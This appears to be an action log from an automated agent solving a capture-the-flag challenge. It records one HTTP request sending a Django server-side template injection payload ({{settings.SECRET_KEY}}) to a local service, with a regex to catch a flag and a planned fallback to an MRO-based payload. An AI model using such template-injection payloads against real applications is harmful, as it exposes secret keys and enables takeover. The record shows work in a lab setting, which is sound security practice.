# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to MRO payload if no flag","directly_call_identifier":"ssti_django_settings_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Host: localhost:32816","method":"GET","query-params":"name={{settings.SECRET_KEY}}","redirect-times":0,"regexp-match":"(?i)(flag\\{|[a-f0-9]{32,})","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32816/greet/"},"next_movements":[{"content":"执行SSTI漏洞利用与Flag提取","id":"ssti_exploit","op":"doing"}]}
```

